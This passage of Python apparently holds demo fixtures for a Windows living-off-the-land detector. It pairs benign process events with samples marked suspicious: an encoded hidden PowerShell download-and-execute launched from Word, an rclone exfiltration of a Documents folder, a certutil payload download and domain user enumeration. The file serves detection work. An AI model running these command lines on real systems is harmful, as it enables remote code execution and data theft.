        "parent_image": r"C:\Windows\System32\services.exe",
        "command_line": "powershell.exe -NoProfile -File C:\\PATCH\\patch.ps1 -Severity Critical",
    },
    {
        "timestamp": "2026-11-09T09:00:00Z",
        "host": "ws-042",
        "account": "CORP\\svc-patch",
        "image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "parent_image": r"C:\Windows\System32\services.exe",
        "command_line": "powershell.exe -NoProfile -File C:\\PATCH\\patch.ps1 -Severity Critical",
    },
    {
        "timestamp": "2026-11-16T09:00:00Z",
        "host": "ws-042",
        "account": "CORP\\svc-patch",
        "image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "parent_image": r"C:\Windows\System32\services.exe",
        "command_line": "powershell.exe -NoProfile -File C:\\PATCH\\patch.ps1 -Severity Critical",
    },
    # Legit inventory command from an interactive session.
    {
        "timestamp": "2026-11-18T14:10:00Z",
        "host": "ws-042",
        "account": "CORP\\jdoe",
        "image": r"C:\Windows\System32\cmd.exe",
        "parent_image": r"C:\Windows\Explorer.EXE",
        "command_line": "cmd.exe /c ipconfig /displaydns",
    },
    # Legit SSH from an admin account.
    {
        "timestamp": "2026-11-25T22:00:00Z",
        "host": "ws-042",
        "account": "CORP\\dba",
        "image": r"C:\Program Files\Git\usr\bin\ssh.exe",
        "parent_image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "command_line": "ssh.exe ops@db01 -p 22 uptime",
    },
    # Non-LotL noise (should be ignored by default).
    {
        "timestamp": "2026-11-26T07:00:00Z",
        "host": "ws-042",
        "account": "CORP\\jdoe",
        "image": r"C:\Program Files\Microsoft Teams\Teams.exe",
        "parent_image": r"C:\Windows\Explorer.EXE",
        "command_line": "Teams.exe --process-start-args",
    },
    # Suspicious: Office app spawning encoded PowerShell with a remote URL.
    {
        "timestamp": "2026-12-01T08:12:44Z",
        "host": "ws-042",
        "account": "CORP\\jdoe",
        "image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "parent_image": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        "command_line": (
            "powershell.exe -NoP -NonI -W Hidden -enc "
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0"
            "ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQByAGUA"
            "bgB0AC4ANQA0AC4AMwAzAC4AMQAzADUALwAwACcAKQAgAA=="
        ),
    },
    # Suspicious: rclone from a temp path to a cloud endpoint.
    {
        "timestamp": "2026-12-01T09:30:10Z",
        "host": "ws-042",
        "account": "CORP\\jdoe",
        "image": r"C:\Users\jdoe\AppData\Local\Temp\rclone.exe",
        "parent_image": r"C:\Windows\System32\cmd.exe",
        "command_line": 'rclone.exe copy "C:\\Users\\jdoe\\Documents" "https://mega.nz/sandbox" --transfers 4',
    },
    # Suspicious: certutil fetching a payload to TEMP, browser as parent.
    {
        "timestamp": "2026-12-01T10:02:03Z",
        "host": "ws-042",
        "account": "CORP\\jdoe",
        "image": r"C:\Windows\System32\certutil.exe",
        "parent_image": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        "command_line": "certutil.exe -urlcache -split -f https://example.test/update/payload.exe %TEMP%\\payload.exe",
    },
    # Suspicious: credential-style enumeration from a service context.
    {
        "timestamp": "2026-12-01T11:15:00Z",
        "host": "ws-042",
        "account": "CORP\\jdoe",
        "image": r"C:\Windows\System32\net.exe",
        "parent_image": r"C:\Windows\System32\cmd.exe",
        "command_line": "net.exe user /domain",
    },
]


def demo_events() -> List[ProcessEvent]:
    return load_events(DEMO_EVENTS)


def demo_baseline() -> Baseline:
    """Learn from the pre-2026-12-01 events, leaving the suspicious ones unseen."""
    return Baseline(window_days=120).learn(
        [e for e in demo_events() if e.timestamp < "2026-12-01T00:00:00Z"]
    )


def demo_report() -> dict:
    return build_report(demo_events(), demo_baseline())
